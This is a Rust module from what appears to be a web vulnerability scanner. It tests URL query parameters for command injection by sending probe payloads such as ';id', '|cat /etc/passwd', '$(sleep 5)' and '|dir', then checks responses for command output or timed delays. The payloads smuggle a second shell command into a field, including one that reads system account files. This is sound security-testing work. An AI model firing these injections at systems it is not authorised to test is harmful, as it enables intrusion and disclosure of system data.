use anyhow::Result;
use regex::Regex;
use url::Url;

use super::Scanner;
use crate::client::HttpClient;
use crate::output::{Finding, Severity};

pub struct CmdInjectionScanner;

impl CmdInjectionScanner {
    pub fn new() -> Self {
        Self
    }
}

struct CmdProbe {
    payload: &'static str,
    signatures: &'static [&'static str],
    blind: bool,
}

const CMD_PROBES: &[CmdProbe] = &[
    // Classic command injection
    CmdProbe {
        payload: ";id",
        signatures: &["uid=", "gid=", "groups="],
        blind: false,
    },
    CmdProbe {
        payload: "|id",
        signatures: &["uid=", "gid=", "groups="],
        blind: false,
    },
    CmdProbe {
        payload: "$(id)",
        signatures: &["uid=", "gid=", "groups="],
        blind: false,
    },
    CmdProbe {
        payload: "`id`",
        signatures: &["uid=", "gid=", "groups="],
        blind: false,
    },
    CmdProbe {
        payload: ";cat /etc/passwd",
        signatures: &["root:x:", "root:*:", "/bin/bash"],
        blind: false,
    },
    CmdProbe {
        payload: "|cat /etc/passwd",
        signatures: &["root:x:", "root:*:"],
        blind: false,
    },
    // Newline injection
    CmdProbe {
        payload: "%0aid",
        signatures: &["uid=", "gid="],
        blind: false,
    },
    CmdProbe {
        payload: "\nid\n",
        signatures: &["uid=", "gid="],
        blind: false,
    },
    // Windows
    CmdProbe {
        payload: "|dir",
        signatures: &["Volume in drive", "<DIR>", "Directory of"],
        blind: false,
    },
    CmdProbe {
        payload: ";dir",
        signatures: &["Volume in drive", "<DIR>"],
        blind: false,
    },
    // Blind - time-based
    CmdProbe {
        payload: ";sleep 5",
        signatures: &[],
        blind: true,
    },
    CmdProbe {
        payload: "|sleep 5",
        signatures: &[],
        blind: true,
    },
    CmdProbe {
        payload: "$(sleep 5)",
        signatures: &[],
        blind: true,
    },
    CmdProbe {
        payload: "`sleep 5`",
        signatures: &[],
        blind: true,
    },
    CmdProbe {
        payload: "& ping -c 5 127.0.0.1 &",
        signatures: &[],
        blind: true,
    },
];

#[async_trait::async_trait]
impl Scanner for CmdInjectionScanner {
    fn name(&self) -> &str {
        "cmdi"
    }

    async fn scan(&self, client: &HttpClient, url: &str) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(_) => return Ok(findings),
        };

        let params: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        if params.is_empty() {
            return Ok(findings);
        }

        // Get THREE baselines to gauge dynamic content on pages like search engines
        let baseline1 = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };
        let baseline2 = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => baseline1.clone(),
        };
        let baseline3 = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => baseline1.clone(),
        };

        // Deduplicate param names
        let mut seen_params = std::collections::HashSet::new();
        let unique_params: Vec<&String> = params.iter()
            .map(|(k, _)| k)
            .filter(|k| seen_params.insert(k.to_string()))
            .collect();

        for &param_name in &unique_params {
            // Output-based detection
            for probe in CMD_PROBES.iter().filter(|p| !p.blind) {
                let test_url = replace_param(url, param_name, probe.payload);
                if let Ok(resp) = client.get(&test_url).await {
                    let status = resp.status().as_u16();
                    if let Ok(body) = resp.text().await {
                        for sig in probe.signatures {
                            // Must NOT appear in ANY baseline (dynamic pages change between requests)
                            if body.contains(sig)
                                && !baseline1.contains(sig)
                                && !baseline2.contains(sig)
                                && !baseline3.contains(sig)
                            {
                                // For /etc/passwd sigs, require multiple passwd-format lines
                                if sig.contains("root:") {
                                    let passwd_lines = body.lines()
                                        .filter(|l| {
                                            let parts: Vec<&str> = l.split(':').collect();
                                            parts.len() >= 6
                                                && parts.iter().all(|p| !p.contains('<') && !p.contains('>'))
                                        })
                                        .count();
                                    if passwd_lines < 5 {
                                        continue;
                                    }
                                }
                                // For id command sigs, require the full uid=N(name) gid=N format
                                if *sig == "uid=" || *sig == "gid=" || *sig == "groups=" {
                                    let re = Regex::new(r"uid=\d+\(\w+\)\s+gid=\d+\(\w+\)").unwrap();
                                    if !re.is_match(&body) {
                                        continue;
                                    }
                                }
                                // Double confirm: re-fetch with two different benign values
                                // (search engines return different results each time)
                                let confirm_url1 = replace_param(url, param_name, "huss_safe_test");
                                let confirm_url2 = replace_param(url, param_name, "huss_verify_check");
                                let mut confirm_has_sig = false;
                                for curl in [&confirm_url1, &confirm_url2] {
                                    if let Ok(confirm_resp) = client.get(curl).await {
                                        if let Ok(confirm_body) = confirm_resp.text().await {
                                            if confirm_body.contains(sig) {
                                                confirm_has_sig = true;
                                                break;
                                            }
                                        }
                                    }
                                }
                                if confirm_has_sig {
                                    continue; // sig appears in normal responses — false positive
                                }
                                findings.push(Finding {
                                    finding_type: "command-injection".to_string(),
                                    severity: Severity::Critical,
                                    url: test_url.clone(),
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(probe.payload.to_string()),
                                    evidence: Some(format!("Command output: '{sig}'")),
                                    status_code: Some(status),
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }

            // Time-based blind detection — proportional delay verification
            for probe in CMD_PROBES.iter().filter(|p| p.blind) {
                let control_url = replace_param(url, param_name, "husstest");

                // 3 control requests to get stable baseline
                let mut ctrl_times = Vec::new();
                for _ in 0..3 {
                    let s = std::time::Instant::now();
                    let ctrl_resp = client.get(&control_url).await;
                    ctrl_times.push(s.elapsed().as_secs_f64());
                    if let Ok(r) = &ctrl_resp {
                        if r.status().as_u16() == 403 {
                            ctrl_times.clear();
                            break;
                        }
                    }
                }
                if ctrl_times.is_empty() { continue; }
                let avg_ctrl = ctrl_times.iter().sum::<f64>() / ctrl_times.len() as f64;

                // Build sleep 5 and sleep 10 variants
                let payload_5 = probe.payload.to_string();
                let payload_10 = payload_5
                    .replace("sleep 5", "sleep 10")
                    .replace("-c 5", "-c 10");

                let test5_url = replace_param(url, param_name, &payload_5);
                let s5 = std::time::Instant::now();
                if let Ok(r5) = client.get(&test5_url).await {
                    let t5 = s5.elapsed().as_secs_f64();
                    if r5.status().as_u16() == 403 { continue; }

                    if t5 >= 4.0 && t5 - avg_ctrl > 3.0 {
                        // Verify with sleep 10 — should take ~2x
                        let test10_url = replace_param(url, param_name, &payload_10);
                        let s10 = std::time::Instant::now();
                        if let Ok(r10) = client.get(&test10_url).await {
                            let t10 = s10.elapsed().as_secs_f64();
                            if r10.status().as_u16() == 403 { continue; }

                            if t10 >= 8.0 && t10 > t5 * 1.5 && t10 - avg_ctrl > 7.0 {
                                findings.push(Finding {
                                    finding_type: "command-injection-blind".to_string(),
                                    severity: Severity::Critical,
                                    url: test5_url,
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(probe.payload.to_string()),
                                    evidence: Some(format!(
                                        "Time-based: sleep(5)={:.1}s, sleep(10)={:.1}s, control={:.1}s (proportional)",
                                        t5, t10, avg_ctrl,
                                    )),
                                    status_code: None,
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

fn replace_param(url: &str, param: &str, value: &str) -> String {
    if let Ok(mut parsed) = Url::parse(url) {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| {
                if k == param {
                    (k.to_string(), value.to_string())
                } else {
                    (k.to_string(), v.to_string())
                }
            })
            .collect();
        parsed.query_pairs_mut().clear();
        for (k, v) in pairs {
            parsed.query_pairs_mut().append_pair(&k, &v);
        }
        parsed.to_string()
    } else {
        url.to_string()
    }
}
